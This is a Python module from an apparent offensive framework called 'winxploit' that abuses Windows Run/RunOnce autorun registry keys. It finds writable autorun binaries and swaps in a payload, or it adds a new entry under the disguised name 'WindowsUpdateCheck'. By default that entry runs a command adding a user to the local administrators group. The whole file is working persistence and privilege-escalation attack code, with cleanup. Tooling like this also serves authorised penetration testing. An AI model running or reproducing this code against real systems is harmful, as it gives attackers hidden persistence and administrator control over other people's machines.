"""
winxploit.modules.escalation.registry.autorun - Autorun Registry Abuse
======================================================================

Exploits Windows autorun registry locations (``Run``, ``RunOnce`` under
both ``HKLM`` and ``HKCU``) by either:

1. **Writable binary**: Replacing a binary referenced by an existing
   autorun entry that the current user can write to.
2. **New entry**: Adding a new autorun entry pointing to an
   attacker-controlled binary.

Autorun entries under HKLM execute at system boot for all users; under
HKCU they execute at user logon.  Entries under HKLM that run as SYSTEM
can provide privilege escalation.

MITRE ATT&CK: T1547.001 (Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import parse_reg_query, sanitize_command_arg

# Standard autorun registry locations
_AUTORUN_LOCATIONS = [
    r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
    r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
    r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
    r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
    r"HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Run",
    r"HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce",
]


class AutorunAbuse(BaseModule):
    """Abuse Windows autorun registry entries to execute arbitrary commands
    at boot or logon.

    The attack flow:
    1. Enumerate autorun entries under Run/RunOnce in HKLM and HKCU.
    2. For ``writable_binary`` target: check file permissions on binaries
       referenced by autorun entries, replace a writable one.
    3. For ``new_entry`` target: add a new autorun value pointing to an
       attacker-controlled binary or command.
    4. Cleanup removes the planted binary or registry value.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/registry/autorun"
    description = (
        "Abuse Windows autorun registry entries (Run/RunOnce) to execute "
        "arbitrary commands at boot or logon"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1547/001/",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#run-at-startup",
        "https://docs.microsoft.com/en-us/windows/win32/setupapi/run-and-runonce-registry-keys",
    ]
    mitre_attack = ["T1547.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Registry modification (Run/RunOnce key)",
        "File created or replaced on disk",
        "Process creation (reg.exe, icacls.exe)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _action_taken: str = ""  # "writable_binary" or "new_entry"
    _original_binary_path: str = ""
    _backup_path: str = ""
    _added_registry_key: str = ""
    _added_registry_value_name: str = ""
    _planted_binary_path: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="KEY_PATH",
            description=(
                "Specific autorun registry key path to target "
                "(e.g. HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run)"
            ),
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="BINARY_PATH",
            description=(
                "Local path to the payload binary to upload; "
                "or remote path of the binary to use for new_entry"
            ),
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute (used for new_entry when BINARY_PATH is empty)",
            option_type=OptionType.STRING,
            required=False,
            default="cmd.exe /c net localgroup administrators <user> /add",
        )
        self.register_option(
            name="TARGET",
            description="Attack strategy: replace a writable binary or add a new entry",
            option_type=OptionType.ENUM,
            required=False,
            default="writable_binary",
            choices=["writable_binary", "new_entry"],
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive probe: enumerate autorun entries and check for
        writable binaries or writable registry keys."""
        try:
            target_mode = self.get_option("TARGET")

            if target_mode == "writable_binary":
                writable = await self._find_writable_autorun_binaries(session)
                if writable:
                    summaries = [
                        f"{w['key']}\\{w['value_name']}: {w['binary_path']}"
                        for w in writable[:3]
                    ]
                    return CheckResult.likely_vulnerable(
                        confidence=0.9,
                        details=(
                            f"Found {len(writable)} autorun entry(ies) with "
                            f"writable binaries: {'; '.join(summaries)}"
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details="No writable autorun binaries found"
                )

            else:  # new_entry
                writable_keys = await self._find_writable_autorun_keys(session)
                if writable_keys:
                    return CheckResult.likely_vulnerable(
                        confidence=0.85,
                        details=(
                            f"Found {len(writable_keys)} writable autorun "
                            f"registry key(s): {', '.join(writable_keys[:3])}"
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details="No writable autorun registry keys found"
                )
        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the autorun abuse attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        try:
            target_mode = self.get_option("TARGET")
            key_path = self.get_option("KEY_PATH")
            binary_path = self.get_option("BINARY_PATH")
            command = self.get_option("COMMAND")

            # Sanitize user-supplied inputs to prevent command injection
            for opt_name, opt_val in [
                ("KEY_PATH", key_path),
                ("BINARY_PATH", binary_path),
                ("COMMAND", command),
            ]:
                if opt_val:
                    try:
                        sanitize_command_arg(opt_val)
                    except ValueError as exc:
                        return ModuleResult.failure(
                            error=f"Invalid {opt_name} value: {exc}",
                            output="\n".join(output_lines),
                        )

            if target_mode == "writable_binary":
                result = await self._run_writable_binary_attack(
                    session, output_lines, artifacts, key_path, binary_path
                )
            else:
                result = await self._run_new_entry_attack(
                    session, output_lines, artifacts, key_path,
                    binary_path, command
                )

            if result is not None:
                return result

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Autorun abuse failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "action": self._action_taken,
                "planted_binary": self._planted_binary_path,
                "registry_key": self._added_registry_key,
                "registry_value": self._added_registry_value_name,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1547.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore the original binary or remove the added registry entry."""
        success = True

        try:
            if self._action_taken == "writable_binary":
                # Restore original binary from backup
                if self._original_binary_path and self._backup_path:
                    restore = await self._exec(
                        session,
                        f'copy /Y "{self._backup_path}" "{self._original_binary_path}"',
                    )
                    if restore[2] != 0:
                        success = False
                    # Remove backup
                    await self._exec(
                        session, f'del /f "{self._backup_path}"'
                    )

            elif self._action_taken == "new_entry":
                # Remove the registry value
                if self._added_registry_key and self._added_registry_value_name:
                    del_cmd = (
                        f'reg delete "{self._added_registry_key}" '
                        f'/v "{self._added_registry_value_name}" /f'
                    )
                    del_result = await self._exec(session, del_cmd)
                    if del_result[2] != 0:
                        success = False

                # Remove planted binary
                if self._planted_binary_path:
                    await self._exec(
                        session, f'del /f "{self._planted_binary_path}"'
                    )

        except Exception:
            success = False

        return success

    # ======================================================================
    # Attack strategies
    # ======================================================================

    async def _run_writable_binary_attack(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
        key_path: str | None,
        binary_path: str | None,
    ) -> ModuleResult | None:
        """Replace a writable binary referenced by an autorun entry.

        Returns ``None`` on success (caller builds the ModuleResult),
        or a ``ModuleResult.failure()`` on error.
        """
        output_lines.append("[*] Strategy: Replace writable autorun binary")

        # Find writable autorun binaries
        writable = await self._find_writable_autorun_binaries(session, key_path)
        if not writable:
            return ModuleResult.failure(
                error="No writable autorun binaries found",
                output="\n".join(output_lines),
            )

        target = writable[0]
        target_binary = target["binary_path"]
        self._original_binary_path = target_binary

        output_lines.append(
            f"[+] Found writable binary: {target_binary}"
        )
        output_lines.append(
            f"    Autorun key: {target['key']}\\{target['value_name']}"
        )
        output_lines.append(
            f"    Permissions: {'; '.join(p['principal'] + ':' + p['permissions'] for p in target.get('weaknesses', []))}"
        )

        # Backup original binary
        backup = f"{target_binary}.bak"
        self._backup_path = backup
        output_lines.append(f"[*] Backing up to: {backup}")
        bak_result = await self._exec(
            session, f'copy /Y "{target_binary}" "{backup}"'
        )
        if bak_result[2] != 0:
            return ModuleResult.failure(
                error=f"Failed to create backup: {bak_result[1] or bak_result[0]}",
                output="\n".join(output_lines),
            )

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.FILE,
                path=backup,
                action=ArtifactAction.CREATED,
                cleanup_command=f'del /f "{backup}"',
                description="Backup of original autorun binary",
            )
        )

        # Replace binary
        if binary_path:
            output_lines.append(f"[*] Uploading payload from: {binary_path}")
            upload_success = await session.upload(binary_path, target_binary)
            if not upload_success:
                return ModuleResult.failure(
                    error="Failed to upload payload binary",
                    output="\n".join(output_lines),
                )
        else:
            # Create a marker file to demonstrate the vulnerability
            mk_result = await self._exec(
                session,
                f'cmd.exe /c "echo WINXPLOIT_AUTORUN_MARKER > "{target_binary}""',
            )
            if mk_result[2] != 0:
                return ModuleResult.failure(
                    error=(
                        f"Failed to replace binary: "
                        f"{mk_result[1] or mk_result[0]}"
                    ),
                    output="\n".join(output_lines),
                )

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.FILE,
                path=target_binary,
                action=ArtifactAction.MODIFIED,
                cleanup_command=f'copy /Y "{backup}" "{target_binary}"',
                description="Replaced autorun binary with payload",
            )
        )

        self._action_taken = "writable_binary"
        self._planted_binary_path = target_binary
        output_lines.append("[+] Autorun binary replaced successfully")
        output_lines.append(
            "[*] Payload will execute at next system boot or user logon"
        )
        return None

    async def _run_new_entry_attack(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
        key_path: str | None,
        binary_path: str | None,
        command: str | None,
    ) -> ModuleResult | None:
        """Add a new autorun registry entry.

        Returns ``None`` on success, or a ``ModuleResult.failure()`` on error.
        """
        output_lines.append("[*] Strategy: Add new autorun registry entry")

        # Find a writable autorun key
        if key_path:
            target_key = key_path
        else:
            writable_keys = await self._find_writable_autorun_keys(session)
            if not writable_keys:
                return ModuleResult.failure(
                    error="No writable autorun registry keys found",
                    output="\n".join(output_lines),
                )
            target_key = writable_keys[0]

        output_lines.append(f"[+] Target registry key: {target_key}")

        # Determine the command/binary to register
        value_data: str
        if binary_path:
            value_data = binary_path
            self._planted_binary_path = binary_path
        elif command:
            value_data = command
        else:
            return ModuleResult.failure(
                error="Either BINARY_PATH or COMMAND must be set for new_entry mode",
                output="\n".join(output_lines),
            )

        # Use a realistic-looking value name
        value_name = "WindowsUpdateCheck"
        self._added_registry_key = target_key
        self._added_registry_value_name = value_name

        output_lines.append(f"[*] Adding value '{value_name}' = '{value_data}'")
        add_cmd = (
            f'reg add "{target_key}" /v "{value_name}" '
            f'/t REG_SZ /d "{value_data}" /f'
        )
        add_result = await self._exec(session, add_cmd)
        if add_result[2] != 0:
            return ModuleResult.failure(
                error=(
                    f"Failed to add registry value: "
                    f"{add_result[1] or add_result[0]}"
                ),
                output="\n".join(output_lines),
            )

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{target_key}\\{value_name}",
                action=ArtifactAction.CREATED,
                cleanup_command=f'reg delete "{target_key}" /v "{value_name}" /f',
                description=(
                    f"Added autorun entry '{value_name}' pointing to "
                    f"'{value_data}'"
                ),
            )
        )

        self._action_taken = "new_entry"
        output_lines.append("[+] Autorun entry added successfully")
        output_lines.append(
            "[*] Command will execute at next system boot or user logon"
        )
        return None

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _enumerate_autorun_entries(
        self, session: Any, key_path: str | None = None
    ) -> list[dict[str, str]]:
        """Enumerate all autorun entries across standard locations.

        Uses the locale-aware ``parse_reg_query`` helper to correctly
        parse ``reg query`` output on non-English Windows.

        Returns a list of dicts with ``key``, ``value_name``, and
        ``value_data`` keys.
        """
        entries: list[dict[str, str]] = []
        locations = [key_path] if key_path else _AUTORUN_LOCATIONS

        for location in locations:
            stdout, _, rc = await self._exec(
                session, f'reg query "{location}"'
            )
            if rc != 0 or not stdout:
                continue

            reg_values = parse_reg_query(stdout)
            for rv in reg_values:
                if rv.name and rv.data:
                    entries.append({
                        "key": location,
                        "value_name": rv.name,
                        "value_data": rv.data,
                    })

        return entries

    @staticmethod
    def _extract_binary_from_autorun(value_data: str) -> str:
        """Extract the executable path from an autorun value."""
        data = value_data.strip()

        # Handle quoted paths
        if data.startswith('"'):
            end_quote = data.find('"', 1)
            if end_quote > 0:
                return data[1:end_quote]

        # Handle unquoted paths
        exe_match = re.match(r"^(.*?\.\w{2,3})(?:\s|$)", data, re.IGNORECASE)
        if exe_match:
            return exe_match.group(1)

        return data

    async def _find_writable_autorun_binaries(
        self, session: Any, key_path: str | None = None
    ) -> list[dict[str, Any]]:
        """Find autorun entries whose referenced binaries are writable.

        Returns a list of dicts with ``key``, ``value_name``,
        ``binary_path``, and ``weaknesses`` keys.
        """
        writable: list[dict[str, Any]] = []
        entries = await self._enumerate_autorun_entries(session, key_path)
        checked_paths: set[str] = set()

        safe_principals = {
            "nt authority\\system",
            "builtin\\administrators",
            "nt service\\trustedinstaller",
        }
        write_perms = {"(F)", "(M)", "(W)", "(WDAC)", "(WD)", "(WO)"}

        for entry in entries:
            binary = self._extract_binary_from_autorun(entry["value_data"])
            if not binary:
                continue

            normalized = binary.lower()
            if normalized in checked_paths:
                continue
            checked_paths.add(normalized)

            # Skip system binaries
            if normalized.startswith("c:\\windows\\"):
                continue

            stdout, _, rc = await self._exec(
                session, f'icacls "{binary}"'
            )
            if rc != 0 or not stdout:
                continue

            weaknesses: list[dict[str, str]] = []
            for line in stdout.splitlines():
                line = line.strip()
                if not line or "Successfully" in line:
                    continue

                match = re.match(r"^\s*([^:]+):(.*)", line)
                if not match:
                    continue

                principal = match.group(1).strip()
                perm_str = match.group(2).strip()

                if principal.lower() in safe_principals:
                    continue

                if any(perm in perm_str for perm in write_perms):
                    weaknesses.append({
                        "principal": principal,
                        "permissions": perm_str,
                    })

            if weaknesses:
                writable.append({
                    "key": entry["key"],
                    "value_name": entry["value_name"],
                    "binary_path": binary,
                    "weaknesses": weaknesses,
                })

        return writable

    async def _find_writable_autorun_keys(
        self, session: Any
    ) -> list[str]:
        """Find autorun registry keys that the current user can write to.

        Returns a list of writable registry key paths.
        """
        writable: list[str] = []

        for location in _AUTORUN_LOCATIONS:
            # HKCU keys are always writable by the current user
            if location.startswith("HKCU"):
                writable.append(location)
                continue

            # For HKLM keys, check if we can write
            # Use a test: try to add and immediately remove a dummy value
            test_name = "__winxploit_test__"
            add_result = await self._exec(
                session,
                f'reg add "{location}" /v "{test_name}" /t REG_SZ /d "test" /f',
            )
            if add_result[2] == 0:
                # Clean up the test value
                await self._exec(
                    session,
                    f'reg delete "{location}" /v "{test_name}" /f',
                )
                writable.append(location)

        return writable
